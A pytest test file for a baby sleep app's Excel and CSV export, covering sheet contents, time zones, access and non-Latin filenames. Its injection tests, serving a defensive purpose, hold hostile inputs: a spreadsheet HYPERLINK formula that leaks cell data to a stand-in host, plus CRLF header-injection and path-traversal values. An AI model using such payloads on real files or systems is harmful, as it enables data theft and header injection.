"""Excel export of the sleep log."""

import csv
import io
import re
import uuid
from datetime import UTC, datetime, time, timedelta

import pytest
from openpyxl import load_workbook

from baby_sleep.models import Baby, EndReason, SleepSession
from baby_sleep.services.export import ENDED_TEXT, _ended_text
from tests.helpers import born_months_before
from tests.test_auto_stop import DAY, at


def _add(client, world, start, end, notes=None):
    body = {"start_at": start, "end_at": end, "notes": notes}
    r = client.post(f"/api/babies/{world.baby_id}/sleep", json=body, headers=world.mom)
    assert r.status_code == 201, r.text
    return r.json()["id"]


def _export(client, world, headers):
    return client.get(f"/api/babies/{world.baby_id}/sleep/export.xlsx", headers=headers)


def test_export_contents(client, world):
    # 23:30 UTC = 01:30 next day in Israel (winter, UTC+2): local dates must be used.
    night = _add(
        client, world, "2026-10-31T23:30:00+00:00", "2026-11-01T05:00:00+00:00", "woke once"
    )
    _add(client, world, "2026-11-01T08:00:00+00:00", "2026-11-01T09:30:00+00:00")
    client.post(
        f"/api/babies/{world.baby_id}/comments",
        json={"body": "Great night", "sleep_session_id": night},
        headers=world.consultant,
    )
    client.post(
        f"/api/babies/{world.baby_id}/comments", json={"body": "General"}, headers=world.dad
    )

    r = _export(client, world, world.mom)
    assert r.status_code == 200
    assert r.headers["content-type"].startswith(
        "application/vnd.openxmlformats-officedocument.spreadsheetml.sheet"
    )
    assert 'filename="Gili-sleep-log-' in r.headers["content-disposition"]

    wb = load_workbook(io.BytesIO(r.content))
    assert wb.sheetnames == ["Sleep log", "Daily totals", "Comments"]

    log = list(wb["Sleep log"].iter_rows(values_only=True))
    assert log[0][:6] == (
        "Sleep day",
        "Night or nap",
        "Fell asleep",
        "Woke up",
        "Duration",
        "Minutes",
    )
    first = log[1]
    # 01:30 local belongs to the night of 31 Oct (the sleep day, #14).
    assert first[0] == datetime(2026, 10, 31) and first[1] == "night"
    assert first[2] == datetime(2026, 11, 1, 1, 30)  # Israel local time, no tz
    assert first[3] == datetime(2026, 11, 1, 7, 0)
    assert first[5] == 330
    assert first[4] == timedelta(minutes=330)  # shown as 5:30 in Excel
    assert first[7] == "woke once" and first[8] == "mom" and first[9] == 1
    assert log[2][0] == datetime(2026, 11, 1) and log[2][1] == "nap"
    assert len(log) == 3

    totals = list(wb["Daily totals"].iter_rows(values_only=True))
    # Per sleep day: the 01:30 night sleep counts for 31 Oct, the nap for 1 Nov.
    assert [(t[0], t[1], t[5]) for t in totals[1:]] == [
        (datetime(2026, 10, 31), 1, 330.0),
        (datetime(2026, 11, 1), 1, 90.0),
    ]

    comments = list(wb["Comments"].iter_rows(values_only=True))
    assert [(c[1], c[3]) for c in comments[1:]] == [
        ("consultant", "Great night"),
        ("dad", "General"),
    ]
    assert comments[2][2] == "general note"


def test_export_ongoing_sleep_and_empty_log(client, world):
    r = _export(client, world, world.mom)
    wb = load_workbook(io.BytesIO(r.content))
    assert wb["Sleep log"].max_row == 1  # headers only
    client.post(f"/api/babies/{world.baby_id}/sleep/start", headers=world.mom)
    wb = load_workbook(io.BytesIO(_export(client, world, world.mom).content))
    row = next(wb["Sleep log"].iter_rows(min_row=2, values_only=True))
    assert row[3] == "still asleep" and row[5] is None


def test_export_access(client, world):
    assert _export(client, world, world.consultant).status_code == 200
    assert _export(client, world, world.stranger).status_code == 404
    assert client.get(f"/api/babies/{world.baby_id}/sleep/export.xlsx").status_code == 401


def test_export_has_where_and_how_columns(client, world):
    """The two tags of #21 are the last columns of the sleep sheet; empty when not said."""
    body = {
        "start_at": "2026-11-01T08:00:00+00:00",
        "end_at": "2026-11-01T09:30:00+00:00",
        "fell_asleep_where": "stroller",
        "fell_asleep_how": "on_their_own",
    }
    r = client.post(f"/api/babies/{world.baby_id}/sleep", json=body, headers=world.mom)
    assert r.status_code == 201, r.text
    _add(client, world, "2026-11-01T12:00:00+00:00", "2026-11-01T13:00:00+00:00")

    wb = load_workbook(io.BytesIO(_export(client, world, world.consultant).content))
    log = list(wb["Sleep log"].iter_rows(values_only=True))
    assert log[0][10:12] == ("Fell asleep where", "Fell asleep how")
    # Existing columns keep their places (Notes is still the 8th).
    assert log[0][7] == "Notes"
    assert log[1][10:12] == ("stroller", "on their own")
    assert log[2][10:12] == (None, None)


def one_sleep_of_each_ending(client, world, db_session_factory) -> None:
    """Four sleeps of a 9-month-old, one per way a sleep ends (#174), oldest first:
    typed in, stopped automatically (a nap left running past its 3 h limit, closed when the
    app is opened), ended with WAKE UP, and one still running."""
    with db_session_factory() as s:
        baby = s.get(Baby, uuid.UUID(world.baby_id))
        assert baby is not None
        baby.birth_date = born_months_before(DAY, 9)
        s.commit()
    base = f"/api/babies/{world.baby_id}/sleep"
    night_before = at(DAY - timedelta(days=1), 19)
    typed = {"start_at": night_before.isoformat(), "end_at": at(DAY, 6, 30).isoformat()}
    assert client.post(base, json=typed, headers=world.mom).status_code == 201
    r = client.post(f"{base}/start", json={"at": at(DAY, 10).isoformat()}, headers=world.mom)
    assert r.status_code == 201, r.text
    client.get(f"{base}/status", headers=world.mom)  # stops the nap at 13:00 (auto_limit)
    r = client.post(f"{base}/start", json={"at": at(DAY, 15).isoformat()}, headers=world.mom)
    assert r.status_code == 201, r.text
    r = client.post(f"{base}/stop", json={"at": at(DAY, 16).isoformat()}, headers=world.mom)
    assert r.status_code == 200, r.text
    assert client.post(f"{base}/start", headers=world.mom).status_code == 201


def test_export_says_how_each_sleep_ended(client, world, db_session_factory):
    """#174: a last column "Ended" (button / automatic / typed), so a guessed end of a
    forgotten sleep isn't read as a real wake-up. "How logged" still says how it started."""
    one_sleep_of_each_ending(client, world, db_session_factory)
    wb = load_workbook(io.BytesIO(_export(client, world, world.consultant).content))
    log = list(wb["Sleep log"].iter_rows(values_only=True))
    assert log[0][-1] == "Ended"
    assert log[0][6] == "How logged" and log[0][10:12] == ("Fell asleep where", "Fell asleep how")
    assert [(row[6], row[-1]) for row in log[1:]] == [
        ("manual", "typed"),
        ("button", "automatic"),  # started with SLEEP, ended by the app at the 3 h limit
        ("button", "button"),
        ("button", None),  # still running: it hasn't ended
    ]
    assert log[2][2:4] == (datetime.combine(DAY, time(10)), datetime.combine(DAY, time(13)))

    # The CSV file has the same column and values; the running sleep's cell is empty.
    rows = _csv_rows(client, world, world.mom)
    assert rows[0][-1] == "Ended"
    assert [r[-1] for r in rows[1:]] == ["typed", "automatic", "button", ""]


def test_every_end_reason_has_a_word_in_the_ended_column():
    """A new way a sleep can end must get its word here, or the download would fail."""
    assert set(ENDED_TEXT) == set(EndReason)


def test_a_finished_sleep_without_a_reason_is_not_shown_as_running():
    """Every path of the app saves a reason with the end time, and since #158 the database
    refuses a finished row without one, so this row can't be read back. Its "Ended" would
    still say "typed" (the database's own default for a finished row), never the empty cell
    of a running sleep: an unsaved row checks the fallback."""
    start = datetime(2026, 11, 1, 8, tzinfo=UTC)
    row = SleepSession(start_at=start, end_at=start + timedelta(hours=1), end_reason=None)
    assert _ended_text(row) == "typed"
    assert _ended_text(SleepSession(start_at=start, end_at=None, end_reason=None)) is None


def test_a_consultants_export_of_an_overdue_open_sleep_says_automatic(
    client, world, db_session_factory
):
    """#176 + #174: a consultant's read never saves the automatic stop, but their file shows
    the overdue sleep as the parents will see it: ended at its limit, "automatic"."""
    with db_session_factory() as s:
        baby = s.get(Baby, uuid.UUID(world.baby_id))
        assert baby is not None
        baby.birth_date = born_months_before(DAY, 9)
        s.commit()
    base = f"/api/babies/{world.baby_id}/sleep"
    r = client.post(f"{base}/start", json={"at": at(DAY, 10).isoformat()}, headers=world.mom)
    assert r.status_code == 201, r.text
    sid = r.json()["id"]

    wb = load_workbook(io.BytesIO(_export(client, world, world.consultant).content))
    last = list(wb["Sleep log"].iter_rows(values_only=True))[-1]
    assert last[3] == datetime.combine(DAY, time(13)) and last[-1] == "automatic"
    assert _csv_rows(client, world, world.consultant)[-1][-1] == "automatic"
    with db_session_factory() as s:  # shown, not saved
        row = s.get(SleepSession, uuid.UUID(sid))
        assert row is not None and row.end_at is None and row.end_reason is None


# ---------- CSV export (#38) and text that looks like a formula (#47) ----------


def _csv_rows(client, world, headers):
    r = client.get(f"/api/babies/{world.baby_id}/sleep/export.csv", headers=headers)
    assert r.status_code == 200, r.text
    assert r.headers["content-type"].startswith("text/csv")
    assert 'filename="Gili-sleep-log-' in r.headers["content-disposition"]
    # A byte order mark, so Excel opens Hebrew notes as UTF-8.
    assert r.content.startswith(b"\xef\xbb\xbf")
    return list(csv.reader(io.StringIO(r.content.decode("utf-8-sig"))))


def test_csv_export_has_the_sleep_log_sheet(client, world):
    """The same columns and rows as the Excel "Sleep log" sheet, as plain text."""
    night = _add(
        client, world, "2026-10-31T23:30:00+00:00", "2026-11-01T05:00:00+00:00", "woke once"
    )
    client.post(
        f"/api/babies/{world.baby_id}/comments",
        json={"body": "Great night", "sleep_session_id": night},
        headers=world.consultant,
    )
    body = {
        "start_at": "2026-11-01T08:00:00+00:00",
        "end_at": "2026-11-01T09:30:20+00:00",
        "fell_asleep_where": "stroller",
        "fell_asleep_how": "on_their_own",
        "notes": "שינה בעגלה",
    }
    r = client.post(f"/api/babies/{world.baby_id}/sleep", json=body, headers=world.mom)
    assert r.status_code == 201, r.text
    client.post(f"/api/babies/{world.baby_id}/sleep/start", headers=world.mom)

    rows = _csv_rows(client, world, world.consultant)
    wb = load_workbook(io.BytesIO(_export(client, world, world.mom).content))
    assert tuple(rows[0]) == next(wb["Sleep log"].iter_rows(values_only=True))
    assert rows[1] == [
        "2026-10-31",
        "night",
        "2026-11-01 01:30",
        "2026-11-01 07:00",
        "5:30",
        "330",
        "manual",
        "woke once",
        "mom",
        "1",
        "",
        "",
        "typed",
    ]
    nap = rows[2]
    assert nap[3:6] == ["2026-11-01 11:30", "1:30", "90.3"]  # seconds kept in the minutes
    assert nap[7] == "שינה בעגלה" and nap[10:12] == ["stroller", "on their own"]
    running = rows[3]
    assert running[3] == "still asleep" and running[4:6] == ["", ""] and running[6] == "button"
    assert running[-1] == ""  # "Ended": not yet
    assert len(rows) == 4


def test_csv_export_access(client, world):
    url = f"/api/babies/{world.baby_id}/sleep/export.csv"
    assert client.get(url, headers=world.consultant).status_code == 200
    assert client.get(url, headers=world.stranger).status_code == 404
    assert client.get(url).status_code == 401


FORMULA_TEXTS = ["=1+1", "+972 50", "-5 min", "@SUM(A1)", "\t=1", "\r=1"]


def test_csv_export_never_starts_a_cell_with_a_formula(client, world):
    """Text typed by members can't become a live formula when the CSV is opened in a
    spreadsheet: a leading = + - @ (or tab / carriage return) gets an apostrophe."""
    for i, text in enumerate(FORMULA_TEXTS):
        _add(
            client,
            world,
            f"2026-11-0{i + 1}T08:00:00+00:00",
            f"2026-11-0{i + 1}T09:00:00+00:00",
            text,
        )
    rows = _csv_rows(client, world, world.mom)
    assert [r[7] for r in rows[1:]] == ["'" + t for t in FORMULA_TEXTS]


def test_export_never_writes_formulas(client, world):
    """#47: notes, comments and names reach Excel as text, never as formulas."""
    _add(client, world, "2026-11-01T08:00:00+00:00", "2026-11-01T09:00:00+00:00", "=1+1")
    client.post(
        f"/api/babies/{world.baby_id}/comments",
        json={"body": '=HYPERLINK("https://example.invalid/?d="&B2,"Open notes")'},
        headers=world.consultant,
    )
    r = client.patch("/api/me", json={"display_name": "=2*21"}, headers=world.dad)
    assert r.status_code == 200, r.text
    client.post(f"/api/babies/{world.baby_id}/comments", json={"body": "hi"}, headers=world.dad)

    wb = load_workbook(io.BytesIO(_export(client, world, world.mom).content))
    formulas = [
        (ws.title, c.coordinate)
        for ws in wb
        for row in ws.iter_rows()
        for c in row
        if c.data_type == "f"
    ]
    assert formulas == []
    # Shown exactly as typed.
    assert wb["Sleep log"]["H2"].value == "=1+1"
    comments = list(wb["Comments"].iter_rows(values_only=True))
    assert comments[1][3].startswith("=HYPERLINK(")
    assert comments[2][1] == "=2*21"


# ---------- a name outside Latin-1 in the file name (#61) ----------
# HTTP headers must be Latin-1, so a Hebrew name in Content-Disposition was a 500. The header
# now has an ASCII ``filename="…"`` for old clients and the real name, percent-encoded, in
# ``filename*=UTF-8''…`` (RFC 6266 / RFC 5987). Synthetic names only.


def _download_name(client, world, name: str, path: str, db_session_factory=None) -> tuple[str, str]:
    """Add a baby called ``name``, download ``path`` and return (header, file bytes).

    A name the API now refuses (a line break, #246) is written straight to the row with
    ``db_session_factory``: a baby added before that rule can still hold one, and the
    header must stay safe for it.
    """
    stored = "Placeholder" if db_session_factory is not None else name
    r = client.post(
        "/api/babies", json={"name": stored, "timezone": "Asia/Jerusalem"}, headers=world.mom
    )
    assert r.status_code == 201, r.text
    baby_id = r.json()["id"]
    if db_session_factory is not None:
        import uuid

        from baby_sleep.models import Baby

        with db_session_factory() as db:
            baby = db.get(Baby, uuid.UUID(baby_id))
            assert baby is not None
            baby.name = name
            db.commit()
    r = client.get(f"/api/babies/{baby_id}/sleep/{path}", headers=world.mom)
    assert r.status_code == 200, r.text
    return r.headers["content-disposition"], r.content


def _star_name(header: str) -> str:
    """The decoded ``filename*=UTF-8''…`` value of a Content-Disposition header."""
    from urllib.parse import unquote

    value = header.split("filename*=UTF-8''", 1)[1].split(";", 1)[0]
    return unquote(value, encoding="utf-8", errors="strict")


def _plain_name(header: str) -> str:
    """The quoted ``filename="…"`` value of a Content-Disposition header."""
    return header.split('filename="', 1)[1].split('"', 1)[0]


def test_export_works_for_a_hebrew_baby_name(client, world):
    """The issue's own test: a Hebrew name no longer breaks the Excel download."""
    r = client.post(
        "/api/babies", json={"name": "נועה", "timezone": "Asia/Jerusalem"}, headers=world.mom
    )
    assert r.status_code == 201, r.text
    baby_id = r.json()["id"]
    r = client.get(f"/api/babies/{baby_id}/sleep/export.xlsx", headers=world.mom)
    assert r.status_code == 200
    assert "filename*=UTF-8''" in r.headers["content-disposition"]


@pytest.mark.parametrize("path", ["export.xlsx", "export.csv"])
def test_hebrew_name_keeps_an_ascii_fallback_and_the_real_name(client, world, path):
    header, _ = _download_name(client, world, "נועה", path)
    ext = path.rsplit(".", 1)[1]
    assert header.startswith("attachment; ")
    header.encode("ascii")  # the whole header is plain ASCII
    # Nothing ASCII is left of the name: the fallback is "sleep-log-<date>.<ext>".
    assert re.fullmatch(rf"sleep-log-\d{{4}}-\d{{2}}-\d{{2}}\.{ext}", _plain_name(header))
    assert re.fullmatch(rf"נועה-sleep-log-\d{{4}}-\d{{2}}-\d{{2}}\.{ext}", _star_name(header))


@pytest.mark.parametrize("path", ["export.xlsx", "export.csv"])
def test_emoji_in_the_name(client, world, path):
    """Emoji are dropped, like any other sign (only letters, digits, space, - and _ stay)."""
    header, _ = _download_name(client, world, "🌙 Luna ✨", path)
    header.encode("ascii")
    assert _plain_name(header).startswith("Luna-sleep-log-")
    # Nothing outside ASCII is left, so there is no second form.
    assert "filename*" not in header


def test_emoji_only_name_falls_back_to_baby(client, world):
    header, _ = _download_name(client, world, "🌙✨", "export.xlsx")
    assert _plain_name(header).startswith("baby-sleep-log-")


@pytest.mark.parametrize(
    ("name", "plain", "star"),
    [
        ("Noa נועה", "Noa-sleep-log-", "Noa-נועה-sleep-log-"),
        ("Зоя Noa", "Noa-sleep-log-", "Зоя-Noa-sleep-log-"),
        ("نور", "sleep-log-", "نور-sleep-log-"),
        # Accents become the plain letter in the fallback; the real name keeps them.
        ("Zoë", "Zoe-sleep-log-", "Zoë-sleep-log-"),
    ],
)
def test_mixed_names(client, world, name, plain, star):
    header, _ = _download_name(client, world, name, "export.xlsx")
    header.encode("ascii")
    assert _plain_name(header).startswith(plain)
    assert _star_name(header).startswith(star)


@pytest.mark.parametrize(
    "name", ['Noa"; filename="evil.exe', "Noa\r\nSet-Cookie: x=1", "a/../b\\c", 'נועה"\r\n']
)
def test_no_header_injection_through_the_name(client, world, db_session_factory, name):
    """Quotes, line breaks and slashes never reach the header (the name keeps letters only)."""
    header, _ = _download_name(client, world, name, "export.xlsx", db_session_factory)
    assert "\r" not in header and "\n" not in header
    assert header.count('"') == 2  # only the pair around the fallback name
    assert "/" not in header.split("filename", 1)[1] and "\\" not in header
    # No extra parameters: "attachment; filename=…" and at most "; filename*=…".
    assert header.count(";") == (2 if "filename*=" in header else 1)


def test_ascii_names_are_unchanged(client, world):
    """A plain English name gives the same header as before (no filename*)."""
    header, _ = _download_name(client, world, "Test Baby 2", "export.csv")
    assert re.fullmatch(
        r'attachment; filename="Test-Baby-2-sleep-log-\d{4}-\d{2}-\d{2}\.csv"', header
    )


def test_content_disposition_helper():
    """The header builder on its own, including input that never came through the name filter."""
    from baby_sleep.routers.sleep import content_disposition

    assert content_disposition("sleep-log-template.csv") == (
        'attachment; filename="sleep-log-template.csv"'
    )
    h = content_disposition("נועה-sleep-log-2026-12-06.xlsx")
    assert h == (
        'attachment; filename="sleep-log-2026-12-06.xlsx"; '
        "filename*=UTF-8''%D7%A0%D7%95%D7%A2%D7%94-sleep-log-2026-12-06.xlsx"
    )
    evil = content_disposition('a"\r\nb; c=d.xlsx')
    assert "\r" not in evil and "\n" not in evil and evil.count('"') == 2
    assert content_disposition("ä.csv").startswith('attachment; filename="a.csv"')
    # "/" is percent-encoded too (quote's safe="" rather than its default "/", review of
    # #223): a bare "/" in filename* could be read as a folder.
    assert content_disposition("a/b.csv") == (
        "attachment; filename=\"ab.csv\"; filename*=UTF-8''a%2Fb.csv"
    )
